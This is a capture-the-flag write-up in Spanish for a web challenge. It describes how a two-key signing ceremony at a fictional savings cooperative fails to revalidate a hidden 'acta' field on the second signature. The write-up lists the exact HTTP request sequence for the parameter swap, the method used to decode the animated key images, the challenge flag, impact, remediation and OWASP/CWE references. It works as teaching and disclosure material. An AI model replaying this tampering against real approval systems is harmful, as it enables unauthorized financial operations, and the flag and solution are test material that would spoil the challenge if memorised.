# Reto cid 50 · Web · «Dos llaves: Caja Yarumo» (100 pts)

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Copia del grupo:** `https://beb96e04e360.vpd.do`
- **Cuentas demo:** `tesoreria` (llave de Tesorería) y `fiscalia` (llave de Fiscalía)
- **Regla rota:** Reglamento §2 — «La ficha de cada acta dice quién puede iniciarla».
  Se ejecutó el acta **reservada** `AY-4FFV9` («Levantamiento del Fondo de Solidaridad»,
  **$480.000.000**, *«Solo la inicia el Consejo de Administración»*) usando solo las dos llaves demo.
- **Marca / flag:** `VDP{lote7_c01_efkongdftcy3qj}`

---

## 01 Resumen

La Caja Yarumo ejecuta cada acta mediante una **ceremonia de firma conjunta** de dos llaves
(Tesorería y Fiscalía). El flujo es: abrir ceremonia para un acta (`POST /ceremonias`), repartir
media clave animada a cada llave, verificar la clave completa en ambas sesiones
(`POST /ceremonia/<id>/clave`) y, por último, **firmar las dos llaves** dentro de una ventana de
5 segundos (`POST /ceremonia/<id>/firma`). El formulario de firma envía un campo oculto
**`acta=<código>`** controlado por el cliente.

El servidor aplica correctamente estos controles:

- `POST /ceremonias` **rechaza** abrir una ceremonia para un acta de tipo *reservada*
  (chequeo de tipo en el servidor: *«Las actas reservadas solo las inicia el Consejo de
  Administración»*).
- La **primera** firma valida que su `acta` coincide con el acta a la que se abrió la ceremonia
  (si no, responde *«Esa firma no vale para esta ceremonia.»*).
- Una misma llave no puede firmar dos veces (*«Tu firma ya está puesta…»*).

**El fallo está en la SEGUNDA firma:** no revalida el campo oculto `acta` contra el acta a la que
se abrió la ceremonia. Toma el valor enviado por el cliente y **ejecuta ese acta**. Esto permite un
ataque de *confused deputy* / manipulación de parámetro (broken function-level authorization):

1. Se abre una ceremonia para un acta **corriente permitida** (`AY-AH4NP`), que pasa el chequeo de
   `POST /ceremonias`.
2. Se completa la clave con las dos llaves y se llega a la fase de firma.
3. La **primera** firma (Tesorería) se envía con el acta **real** (`AY-AH4NP`) → pasa la validación
   y queda registrada como primera firma.
4. La **segunda** firma (Fiscalía) se envía con `acta=AY-4FFV9` (la **reservada**). El servidor la
   acepta sin revalidar y **ejecuta `AY-4FFV9`**.

La constancia resultante evidencia la discrepancia que el propio sistema registra por separado:
**«Abierta para el acta: AY-AH4NP»** pero **Ejecutada: AY-4FFV9**, mientras `AY-AH4NP` sigue
*Pendiente*. Al ejecutarse el acta reservada, la aplicación muestra la marca.

No se usó fuerza bruta ni se tocó ningún otro host. La «barrera» de los símbolos animados (APNG) es
solo un apoyo anti-captura: cada llave recibe su media clave completa; un único operador con las dos
sesiones las lee sin problema. Las animaciones se leyeron **decodificando la deriva de los puntos
por segmentos** (la dirección del fondo cambia cada 16 frames); no es un control de acceso.

---

## 02 Pasos para reproducir

> Dos sesiones/cookies independientes, una por cuenta (`tesoreria` y `fiscalia`). CSRF ligado a la
> sesión (doble envío: campo `_csrf` en formularios y header `X-CSRF-Token` en los `fetch` de la
> sala). Los cuerpos van en `application/x-www-form-urlencoded`. Se omiten tokens/cookies.

### 0) Iniciar sesión en ambas cuentas
```
POST /ingresar   usuario=tesoreria & clave=<...> & _csrf=<...>   -> 303 /actas  (cookie uid=tesoreria)
POST /ingresar   usuario=fiscalia  & clave=<...> & _csrf=<...>   -> 303 /actas  (cookie uid=fiscalia)
```

### 1) (Opcional, para contexto) Confirmar que la vía directa SÍ está protegida
```
POST /ceremonias   _csrf=<ses> & acta=AY-4FFV9        (sesión tesoreria o fiscalia)
  -> 303 /actas
  -> flash: "Las actas reservadas solo las inicia el Consejo de Administración."
```
Es decir, el acta reservada **no** se puede abrir directamente (chequeo de tipo correcto).

### 2) Abrir una ceremonia para un acta CORRIENTE permitida
```
GET  /actas/AY-AH4NP                                   -> formulario con _csrf de sesión
POST /ceremonias   _csrf=<ses> & acta=AY-AH4NP         (sesión tesoreria)
  -> 303 /ceremonia     (se crea la ceremonia, atada a AY-AH4NP; id interno de 16 hex)
```

### 3) La otra llave entra a la sala (fase pasa a «clave»)
```
GET  /ceremonia                                        (sesión fiscalia) -> data-ceremonia=<id>, data-csrf
POST /ceremonia/<id>/entrar   _csrf=<ses-fis>          -> 303 /ceremonia
GET  /ceremonia/estado   (Accept: application/json)    -> {"fase":"clave", ...}
```

### 4) Leer las dos medias claves animadas y verificar la clave
Cada sesión descarga **su** media clave (APNG de 80 frames, 640×288, 1-bit):
```
GET /ceremonia/<id>/mitad   (sesión tesoreria) -> APNG (4 símbolos de Tesorería)
GET /ceremonia/<id>/mitad   (sesión fiscalia)  -> APNG (4 símbolos de Fiscalía)
```
Los 4 símbolos son los puntos que **se mueven al revés** del fondo. Se extraen decodificando la
deriva **por segmentos** (la dirección del fondo cambia cada 16 frames; 5 segmentos): para cada
segmento se detecta la deriva dominante del fondo (máximo solape entre frames consecutivos) y se
acumula `coincidencia(deriva_opuesta) − coincidencia(deriva_fondo)`; el resultado se desenfoca,
normaliza e invierte, dejando los 4 glifos legibles. Alfabeto: `A C E H J K P T U X Y 3 4 6 7`.

En la ejecución registrada la clave fue **Tesorería=`7CE7`** y **Fiscalía=`H4T7`**. Cada dispositivo
envía la clave **completa** (ambas mitades):
```
POST /ceremonia/<id>/clave   tesoreria=7CE7 & fiscalia=H4T7 & _csrf=<ses>   (sesión tesoreria,
                             header X-CSRF-Token)  -> {"ok":true}
POST /ceremonia/<id>/clave   tesoreria=7CE7 & fiscalia=H4T7 & _csrf=<ses>   (sesión fiscalia)
                                                  -> {"ok":true}
GET  /ceremonia/estado                            -> {"fase":"firma","yo_lista":true,"otra_lista":true}
```
> Nota de alarma: 4 claves equivocadas cancelan la ceremonia; por eso conviene leer bien los símbolos
> antes de enviar. Se enviaron las dos claves correctas de una sola vez.

### 5) EXPLOTACIÓN — primera firma real, segunda firma con el acta reservada
```
# Primera firma: Tesorería, con el acta REAL de la ceremonia
POST /ceremonia/<id>/firma   acta=AY-AH4NP & _csrf=<ses-tes>   (header X-CSRF-Token)
  -> {"ok":true,"terminada":false}
GET  /ceremonia/estado   (sesión fiscalia)   -> {"primera":"otra","margen_ms":~4700}

# Segunda firma: Fiscalía, SUSTITUYENDO el acta por la RESERVADA (dentro de los 5 s)
POST /ceremonia/<id>/firma   acta=AY-4FFV9 & _csrf=<ses-fis>   (header X-CSRF-Token)
  -> {"ok":true,"terminada":true}          <-- ACEPTADA sin revalidar contra la ceremonia
GET  /ceremonia/estado                       -> {"ceremonia":null,"fase":"libre"}
```

### 6) Verificar la ejecución del acta reservada y leer la marca
```
GET /actas/AY-4FFV9     -> estado "Ejecutada" + sección constancia:
    Ceremonia:               C-BE4E34
    Abierta para el acta:    AY-AH4NP        (data-abierta-con)  <-- DISCREPANCIA
    Primera firma:           Tesorería · 22 de diciembre de 2026, 12:37:58
    Segunda firma:           Fiscalía  · 22 de diciembre de 2026, 12:37:59
    Ejecutada:               22 de diciembre de 2026, 12:37:59
    Marca:                   VDP{lote7_c01_efkongdftcy3qj}   (data-marca)

GET /actas/AY-AH4NP     -> estado "Pendiente"   (el acta de apertura NO se ejecutó)
```

**Contraste (controles correctos verificados, para delimitar la causa raíz):**
- Abrir `AY-4FFV9` directamente → rechazado por tipo (paso 1).
- Enviar `acta=AY-4FFV9` en la **primera** firma (ceremonia atada a un corriente) →
  `{"error":"Esa firma no vale para esta ceremonia."}` (la primera firma **sí** valida).
- Firmar dos veces con la misma llave → `{"error":"Tu firma ya está puesta. Falta la de la otra llave."}`.

La única puerta abierta es la **segunda** firma: no revalida `acta`.

---

## 03 Impacto

- **Rotura de la regla de autorización por acta (Reglamento §2).** El acta reservada `AY-4FFV9`
  —cuya ficha indica explícitamente que *«Solo la inicia el Consejo de Administración, reunido en
  pleno»* y que **no muestra botón de inicio para ninguna de las dos llaves**— fue **ejecutada**
  usando únicamente las dos llaves operativas (Tesorería y Fiscalía).
- **Severidad: crítica (broken function-level authorization / confused deputy).** El acta reservada
  autoriza *«sacar del Fondo de Solidaridad los recursos inmovilizados»* por **$480.000.000**,
  afectando *«el ahorro de los 1.214 asociados»*. En el modelo de la Caja, es un movimiento
  irreversible («un acta ejecutada no se deshace»): se consuma una operación de alto valor que el
  control de dos llaves y la restricción «solo el Consejo» debían impedir.
- **El control visible es solo de interfaz.** La protección del acta reservada se aplica en
  `POST /ceremonias` (apertura) pero **no** en la ejecución (segunda firma). Un atacante con dos
  sesiones legítimas de bajo privilegio puede ejecutar cualquier acta —incluida la reservada— con
  el único requisito de poder abrir una ceremonia para **cualquier** acta corriente.
- **La doble llave no mitiga el fallo.** La firma conjunta se cumple formalmente (dos firmas, dos
  llaves, dentro de los 5 s), pero el objeto firmado por la segunda llave **no es** el que autorizó
  la ceremonia; el sistema registra la discrepancia en su propia constancia
  (`Abierta para el acta ≠ Ejecutada`) pero igualmente ejecuta.

---

## 04 Remediación sugerida

1. **Revalidar el acta en CADA firma contra el acta vinculada a la ceremonia** (fuente de verdad del
   lado del servidor), no solo en la primera. La segunda firma debe rechazarse con el mismo criterio
   que la primera si `firma.acta ≠ ceremonia.acta`.
2. **Mejor aún: no aceptar `acta` del cliente en la firma.** La ceremonia ya conoce su acta; derivar
   el objetivo de ejecución del estado de la ceremonia (identificada por su `id` y la sesión), e
   ignorar/eliminar el campo oculto `acta` del formulario de firma.
3. **Centralizar la autorización de inicio/ejecución.** Aplicar el chequeo de tipo (`reservada` ⇒
   solo Consejo) y de «quién puede iniciar» **en el momento de la ejecución**, no solo en la
   apertura. La decisión de autorización debe comprobarse justo antes de ejecutar el acta.
4. **Validación de consistencia de la constancia.** Si `Abierta para el acta ≠ acta a ejecutar`,
   abortar la ceremonia y registrar el intento como anomalía de seguridad (la aplicación ya detecta
   la discrepancia; debe convertirla en un fallo, no en una ejecución con marca).
5. **Defensa en profundidad:** registrar en el flujo una comprobación explícita de que las dos
   firmas corresponden al **mismo** objeto autorizado y a llaves distintas, y rechazar tipos de acta
   no permitidos para el rol del firmante.

---

## 05 Referencias

- OWASP API Security Top 10 (2023): **API1:2023 Broken Object Level Authorization** y
  **API5:2023 Broken Function Level Authorization** (autorización por objeto/función comprobada de
  forma inconsistente entre pasos de un mismo flujo).
- CWE-639: *Authorization Bypass Through User-Controlled Key* (parámetro `acta` controlado por el
  cliente que decide el objeto ejecutado).
- CWE-840: *Business Logic Errors* — control aplicado en la apertura pero no en la ejecución.
- CWE-441: *Confused Deputy* (la segunda firma, con permisos del flujo, actúa sobre un objeto que la
  autorización inicial no cubría).
- Reglamento de la Caja Yarumo (`GET /reglamento`), §2 «Las actas» y §4 «Las firmas».

---

### Anexo — Evidencia (carpeta `evidencia/`, sin tokens)

- `constancia_AY-4FFV9_MARCA.html` — ficha de `AY-4FFV9` ya **Ejecutada**: `data-abierta-con=AY-AH4NP`,
  primera/segunda firma y `data-marca = VDP{lote7_c01_efkongdftcy3qj}`.
- `10_exploit_firma_acta_swap.txt` — secuencia exacta de peticiones/respuestas del ataque y de los
  controles correctos verificados.
- `exploit2.json` — respuesta de la segunda firma (`{"ok":true,"terminada":true}`) con `acta=AY-4FFV9`.
- `h2_firma_tes.json` / `h2_firma_fis.json` — rechazo de `acta=AY-4FFV9` en la **primera** firma
  (`"Esa firma no vale para esta ceremonia."`), que delimita la causa raíz en la segunda.
- `h1_open_tes_resp.txt` — rechazo de `POST /ceremonias acta=AY-4FFV9` (chequeo de tipo correcto).
- `00_flujo_normal.txt` + `constancia_normal_AY-MYE4R.html` — ceremonia normal de principio a fin y su
  constancia (base de comparación, como pide la pista oficial).
- `seg_s_tes.png` / `seg_s_fis.png` — medias claves de la ceremonia explotada decodificadas
  (`7CE7` / `H4T7`) con el método por segmentos; `ceremonia.js` y `scripts/decseg.py`, el decodificador.
- `FLAG.txt` — `VDP{lote7_c01_efkongdftcy3qj}`.
